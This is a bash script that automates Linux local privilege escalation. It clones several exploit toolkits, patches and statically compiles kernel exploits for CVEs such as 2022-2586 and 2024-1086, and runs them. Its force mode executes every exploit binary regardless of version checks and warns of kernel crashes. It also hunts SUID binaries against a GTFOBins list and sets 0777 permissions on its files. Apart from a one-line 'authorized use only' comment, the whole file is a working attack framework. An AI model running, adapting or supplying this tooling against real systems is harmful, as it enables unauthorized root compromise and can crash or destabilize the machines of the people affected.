#!/usr/bin/env bash
# deepseek.sh - Linux LPE automated installation and execution framework
# Purpose: use only in authorized penetration testing, CTF, or owned environments.
set -uo pipefail

# ---------- Basic configuration ----------
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
FILES_DIR="${SCRIPT_DIR}/files"
LPE_TOOLKIT_REPO="https://github.com/portbuster1337/lpe-toolkit.git"
SKELETONKEY_REPO="https://github.com/KaraZajac/SKELETONKEY.git"
GTFOBINS_CLI_REPO="https://github.com/supunhg/GTFOBins-CLI.git"

# GCC 14+ treats implicit-function-declaration as an error; downgrade to warning
WARN_DOWNGRADE="-Wno-error=implicit-function-declaration -Wno-error=implicit-int \
-Wno-error=int-conversion -Wno-error=incompatible-pointer-types"

# Multiarch include dir (for bits/wordsize.h on Debian/Ubuntu/WSL)
MULTIARCH="$(gcc -print-multiarch 2>/dev/null || true)"
MULTIARCH_INC=""
[[ -n "$MULTIARCH" && -d "/usr/include/$MULTIARCH" ]] && MULTIARCH_INC="-I/usr/include/$MULTIARCH"

CFLAGS_STATIC="-static -O2 -s $WARN_DOWNGRADE $MULTIARCH_INC"
EXPLOIT_TIMEOUT="${EXPLOIT_TIMEOUT:-120}"
TOTAL_STEPS=12
CURRENT_STEP=0

# ---------- Colored output ----------
R='\033[0;31m'; G='\033[0;32m'; Y='\033[1;33m'; B='\033[0;34m'; NC='\033[0m'
info()  { echo -e "${B}[*]${NC} $*"; }
ok()    { echo -e "${G}[+]${NC} $*"; }
warn()  { echo -e "${Y}[!]${NC} $*"; }
err()   { echo -e "${R}[-]${NC} $*" >&2; }

# ---------- Progress bar ----------
progress() {
    CURRENT_STEP=$((CURRENT_STEP + 1))
    local pct=$(( CURRENT_STEP * 100 / TOTAL_STEPS ))
    local bar_len=$(( pct / 2 ))
    printf "\r${B}[Progress]${NC} [%-50s] %3d%%  %s" \
        "$(printf '#%.0s' $(seq 1 $bar_len 2>/dev/null))" \
        "$pct" "$1"
    [[ $pct -eq 100 ]] && echo
}

# ---------- Dependency check ----------
check_dep() {
    local missing=()
    for cmd in git curl go make gcc; do
        command -v "$cmd" >/dev/null 2>&1 || missing+=("$cmd")
    done
    if [[ ${#missing[@]} -gt 0 ]]; then
        err "Missing required tools: ${missing[*]}"
        info "Install: sudo apt install git curl gcc make golang-go   (Debian/Ubuntu)"
        info "or:      sudo dnf install git curl gcc make golang        (RHEL/Alma)"
        return 1
    fi
    ok "Dependency check passed (git, curl, gcc, go, make)"

    # Sanity check: bits/wordsize.h must be present for cve_2021_22555
    if ! echo '#include <bits/wordsize.h>' | gcc -x c -E - >/dev/null 2>&1; then
        warn "bits/wordsize.h missing — run: sudo apt install --reinstall libc6-dev"
        warn "  (cve_2021_22555 will be skipped otherwise)"
    fi
    return 0
}

# ---------- Patch known-broken sources ----------
# Runs idempotently; safe to call before every build.
patch_sources() {
    local root="${1:-${FILES_DIR}/lpe-toolkit}/exploits"
    [[ -d "$root" ]] || { warn "patch_sources: $root not found"; return 0; }
    local f

    # 1. cve_2022_2586.c : add <arpa/inet.h> for htonl/htons/inet_addr
    f="$root/cve_2022_2586.c"
    if [[ -f "$f" ]] && ! grep -qE '^#include <arpa/inet\.h>' "$f"; then
        sed -i '1i #include <arpa/inet.h>' "$f"
        ok "patched: cve_2022_2586.c (+arpa/inet.h)"
    fi

    # 2. cve_2024_1086/src/main.c : add <sys/time.h> for gettimeofday
    f="$root/cve_2024_1086/src/main.c"
    if [[ -f "$f" ]] && ! grep -qE '^#include <sys/time\.h>' "$f"; then
        sed -i '1i #include <sys/time.h>' "$f"
        ok "patched: cve_2024_1086/src/main.c (+sys/time.h)"
    fi

    # 3. cve_2024_1086/src/net.h : fix prototype recv_ipv4_udp() -> (int)
    f="$root/cve_2024_1086/src/net.h"
    if [[ -f "$f" ]] && grep -q 'void recv_ipv4_udp();' "$f"; then
        sed -i 's/void recv_ipv4_udp();/void recv_ipv4_udp(int content_len);/' "$f"
        ok "patched: cve_2024_1086/src/net.h (recv_ipv4_udp prototype)"
    fi
}

# ---------- Static compilation helper (gcc, output next to the .c file) ----------
# For every top-level .c under <dir>: gcc -static ... -o <same-dir>/<name> <src>
# Files under */src/ are skipped (multi-file projects handled by build-exploits.sh).
static_compile_dir() {
    local dir="$1"
    [[ -d "$dir" ]] || return 0
    local ok_count=0 fail_count=0
    while IFS= read -r -d '' src; do
        [[ "$src" == */src/* ]] && continue        # multi-file project -> skip
        local out="${src%.c}"
        [[ -x "$out" ]] && continue
        local outdir; outdir=$(dirname "$out")
        info "gcc -static: $src"
        info "          -> $outdir/$(basename "$out")"
        if gcc $CFLAGS_STATIC -o "$out" "$src"; then
            ok_count=$((ok_count + 1))
            ok "Built: $(basename "$out")  (in $outdir)"
        else
            fail_count=$((fail_count + 1))
            warn "gcc failed: $src"
        fi
    done < <(find "$dir" -maxdepth 2 -name '*.c' -print0 2>/dev/null)
    [[ $ok_count   -gt 0 ]] && ok   "gcc static compilation: $ok_count succeeded"
    [[ $fail_count -gt 0 ]] && warn "gcc static compilation: $fail_count failed"
    return 0
}

# ---------- Install lpe-toolkit ----------
install_lpe_toolkit() {
    local dst="${FILES_DIR}/lpe-toolkit"
    if [[ -d "$dst/.git" ]]; then
        info "lpe-toolkit already exists, skipping clone."
    else
        info "Cloning portbuster1337/lpe-toolkit ..."
        git clone --depth=1 "$LPE_TOOLKIT_REPO" "$dst" || { err "Clone failed"; return 1; }
    fi
    progress "Clone lpe-toolkit"

    # Patch BEFORE build-exploits.sh so the fixed sources get compiled
    patch_sources "$dst"

    if [[ -x "$dst/build-exploits.sh" ]]; then
        info "Running lpe-toolkit build script ..."
        # Export permissive CFLAGS in case the script honours it
        (
            cd "$dst" || exit 1
            CFLAGS="$WARN_DOWNGRADE $MULTIARCH_INC" ./build-exploits.sh
        ) 2>&1 | tee "$dst/build-exploits.log"
        [[ ${PIPESTATUS[0]} -ne 0 ]] && warn "build-exploits.sh returned non-zero; see $dst/build-exploits.log"
    fi

    if [[ -f "$dst/go.mod" && ! -x "$dst/lpe-toolkit" ]]; then
        info "Go building lpe-toolkit main program ..."
        (cd "$dst" && CGO_ENABLED=1 go build -ldflags="-s -w" -o lpe-toolkit .) || warn "Go build failed"
    fi

    # Retry any top-level .c that build-exploits.sh missed
    static_compile_dir "$dst/exploits"
    progress "Build lpe-toolkit"
}

# ---------- Install SKELETONKEY ----------
install_skeletonkey() {
    local dst="${FILES_DIR}/skeletonkey"
    if [[ -d "$dst/.git" ]]; then
        info "SKELETONKEY already exists, skipping clone."
    else
        info "Cloning KaraZajac/SKELETONKEY ..."
        git clone --depth=1 "$SKELETONKEY_REPO" "$dst" || { warn "SKELETONKEY clone failed (optional)"; return 0; }
    fi
    if [[ -x "$dst/install.sh" ]]; then
        info "Running SKELETONKEY install.sh ..."
        (cd "$dst" && ./install.sh) 2>/dev/null || warn "install.sh failed"
    fi
    local bin
    bin=$(find "$dst" -maxdepth 2 -type f -perm -111 \( -name 'skeletonkey' -o -name 'SKELETONKEY' \) 2>/dev/null | head -n1)
    if [[ -n "$bin" ]]; then
        ln -sf "$bin" "${dst}/skeletonkey.bin" 2>/dev/null
        ok "SKELETONKEY ready: $bin"
    else
        warn "No executable main program found in SKELETONKEY directory"
    fi
    progress "Install SKELETONKEY"
}

# ---------- Install GTFOBins CLI ----------
install_gtfobins() {
    local dst="${FILES_DIR}/GTFOBins-CLI"
    if [[ -d "$dst/.git" ]]; then
        info "GTFOBins-CLI already exists, skipping clone."
    else
        info "Cloning supunhg/GTFOBins-CLI ..."
        git clone --depth=1 "$GTFOBINS_CLI_REPO" "$dst" || { warn "GTFOBins-CLI clone failed (optional)"; return 0; }
    fi
    if command -v pip3 >/dev/null 2>&1; then
        info "Installing gtfobins-cli via pip3 ..."
        pip3 install --quiet --user gtfobins-cli 2>/dev/null || warn "pip install failed; will use repo script"
    fi
    if [[ -f "$dst/gtfobins_cli.py" ]]; then
        cat > "${dst}/gtfobins" <<'EOF'
#!/usr/bin/env bash
exec python3 "$(dirname "$0")/gtfobins_cli.py" "$@"
EOF
        chmod +x "${dst}/gtfobins"
    fi
    progress "Install GTFOBins"
}

# ---------- Set permissions ----------
set_permissions() {
    info "Setting files directory permissions to 0777 ..."
    chmod -R 0777 "$FILES_DIR" 2>/dev/null
    find "$FILES_DIR" -maxdepth 1 -exec chmod 0777 {} \; 2>/dev/null
    ok "Permissions set: files/ and files/* -> 0777"
    progress "Set permissions"
}

# ---------- Main installation flow ----------
do_install() {
    echo -e "${G}=== DeepSeek LPE Installer ===${NC}"
    check_dep || exit 1

    mkdir -p "$FILES_DIR"
    progress "Create files directory"

    install_lpe_toolkit
    install_skeletonkey
    install_gtfobins

    info "Running gcc -static compilation for all remaining C sources under files ..."
    static_compile_dir "$FILES_DIR"
    progress "gcc static compilation scan"

    set_permissions

    echo
    ok "Installation complete!"
    echo -e "  File location: ${B}${FILES_DIR}${NC}"
    echo -e "  Run directly: ${B}./deepseek.sh${NC}"
    echo -e "  Force (try all exploits): ${B}./deepseek.sh --force${NC}"
    echo -e "  Audit only:   ${B}./deepseek.sh --dry-run${NC}"
    echo -e "  Skip specific: ${B}./deepseek.sh --skip dirtypipe,pwnkit${NC}"
}

# ---------- Force-flag auto-detection ----------
lpe_detect_force_flag() {
    local bin="$1"; [[ -x "$bin" ]] || return 1
    local help; help=$("$bin" --help 2>&1 || true)
    local f
    for f in --force --ignore-checks --ignore-version --all --unsafe --no-version-check --no-precheck; do
        grep -q -- "$f" <<<"$help" && { echo "$f"; return 0; }
    done
    return 1
}

# ---------- Run lpe-toolkit ----------
run_lpe_toolkit() {
    local bin
    bin=$(find "${FILES_DIR}/lpe-toolkit" -maxdepth 2 -type f -perm -111 -name 'lpe-toolkit' 2>/dev/null | head -n1)
    [[ -z "$bin" ]] && { warn "No lpe-toolkit executable found, skipping."; return 1; }

    local force_flag
    if force_flag=$(lpe_detect_force_flag "$bin"); then
        info "lpe-toolkit supports force flag: $force_flag"
        info "Running lpe-toolkit $force_flag $* ..."
        "$bin" "$force_flag" "$@" 2>&1 | tee -a "${FILES_DIR}/lpe-toolkit.log"
    else
        info "Running lpe-toolkit $* ..."
        "$bin" "$@" 2>&1 | tee -a "${FILES_DIR}/lpe-toolkit.log"
    fi
    return "${PIPESTATUS[0]}"
}

# ---------- Brute-force every exploit binary ----------
run_bruteforce_exploits() {
    local exploits_dir="${FILES_DIR}/lpe-toolkit/exploits"
    [[ -d "$exploits_dir" ]] || { warn "No exploits directory at: $exploits_dir"; return 1; }

    local log="${FILES_DIR}/bruteforce.log"
    : > "$log"

    warn "FORCE mode: running every exploit binary, ignoring version checks."
    warn "This may crash the kernel. Use a VM / snapshot."
    info "Timeout per exploit: ${EXPLOIT_TIMEOUT}s (override with EXPLOIT_TIMEOUT=...)"

    local count=0 succeeded=0
    while IFS= read -r -d '' bin; do
        count=$((count + 1))
        echo "===== [$count] $bin =====" | tee -a "$log"
        local rc
        if command -v timeout >/dev/null 2>&1; then
            timeout "$EXPLOIT_TIMEOUT" "$bin" 2>&1 | tee -a "$log"; rc=${PIPESTATUS[0]}
        else
            "$bin" 2>&1 | tee -a "$log"; rc=${PIPESTATUS[0]}
        fi
        echo "----- exit: $rc -----" | tee -a "$log"
        [[ $rc -eq 0 ]] && succeeded=$((succeeded + 1))
    done < <(find "$exploits_dir" -maxdepth 3 -type f -perm -111 -print0 2>/dev/null)

    ok "Brute-force run finished: $count binaries, $succeeded with exit 0."
    info "Full log: $log"
    return 0
}

# ---------- Run SKELETONKEY ----------
run_skeletonkey() {
    local bin
    bin=$(find "${FILES_DIR}/skeletonkey" -maxdepth 2 -type f -perm -111 \( -name 'skeletonkey' -o -name 'skeletonkey.bin' \) 2>/dev/null | head -n1)
    [[ -z "$bin" ]] && { warn "No SKELETONKEY executable found, skipping."; return 1; }
    info "Running SKELETONKEY (--auto --i-know) ..."
    "$bin" --auto --i-know 2>&1 | tee -a "${FILES_DIR}/skeletonkey.log"
    return "${PIPESTATUS[0]}"
}

# ---------- GTFOBins check ----------
run_gtfobins_check() {
    info "GTFOBins quick check: find SUID binaries and compare with common GTFOBins entries ..."
    local gtfobins_list="${FILES_DIR}/gtfobins.list"
    cat > "$gtfobins_list" <<'EOF'
bash
sh
dash
find
vim
vi
nano
less
more
man
awk
gawk
python
python3
perl
ruby
lua
tar
zip
gcc
cc
make
env
nice
timeout
watch
xargs
flock
sed
tee
cp
mv
chmod
chown
mount
umount
docker
podman
EOF
    local found_any=0
    while IFS= read -r suid; do
        local name; name=$(basename "$suid")
        if grep -qx "$name" "$gtfobins_list"; then
            echo -e "  ${Y}[GTFOBins hit]${NC} $suid  (try: GTFOBins technique for $name)"
            found_any=1
        fi
    done < <(find / -xdev -perm -4000 -type f 2>/dev/null)
    if [[ $found_any -eq 0 ]]; then
        info "No common GTFOBins entries found among SUID binaries."
    else
        info "Cross-check the hits above at https://gtfobins.github.io/"
    fi
}

# ---------- Run-all entry ----------
run_all() {
    [[ -d "$FILES_DIR" ]] || { err "files/ missing. Run: ./deepseek.sh --install"; exit 1; }

    local force=0; local args=(); local a
    for a in "$@"; do
        case "$a" in
            --force|--all|--brute) force=1 ;;
            *) args+=("$a") ;;
        esac
    done

    echo -e "${G}=== DeepSeek LPE Run Phase ===${NC}"
    [[ $force -eq 1 ]] && warn "FORCE mode enabled: version check will be ignored where possible."

    run_lpe_toolkit "${args[@]}"
    [[ $force -eq 1 ]] && run_bruteforce_exploits
    run_skeletonkey
    run_gtfobins_check

    echo
    ok "Run phase finished. Log files: ${FILES_DIR}/*.log"
    echo -e "  If you still do not have root, try:"
    echo -e "    ${B}${FILES_DIR}/lpe-toolkit/lpe-toolkit -v${NC}   (verbose troubleshooting)"
    echo -e "    ${B}${FILES_DIR}/lpe-toolkit/lpe-toolkit --just-build${NC} (confirm exploit paths)"
}

# ---------- Entry point ----------
case "${1:-}" in
    --install|-i) do_install ;;
    --patch|-p)   patch_sources "${FILES_DIR}/lpe-toolkit"; static_compile_dir "${FILES_DIR}/lpe-toolkit/exploits" ;;
    --help|-h)
        cat <<EOF
Usage: $0 [options]

  --install, -i     Install all components into files/, set permissions, gcc -static compile all C sources
  --patch, -p       Re-apply source patches and retry gcc compilation (no clone)
  (no arguments)    Run all privilege escalation components
  --force, --all, --brute
                    FORCE mode: skip version checks + brute-run every exploit binary
                    (${EXPLOIT_TIMEOUT}s timeout each). May crash the kernel.

Passthrough options (when --install not used):
  --dry-run         Only show lpe-toolkit exploit plan
  --skip LIST       Skip specified exploit (comma-separated)
  -q, --quiet       lpe-toolkit quiet mode
  -v, --verbose     lpe-toolkit verbose output

Environment:
  EXPLOIT_TIMEOUT   Per-exploit timeout (default: 120)

Examples:
  $0 --install
  $0 --patch
  $0 --force
  $0 --dry-run
  $0 --skip dirtypipe,pwnkit
EOF
        ;;
    *) run_all "$@" ;;
esac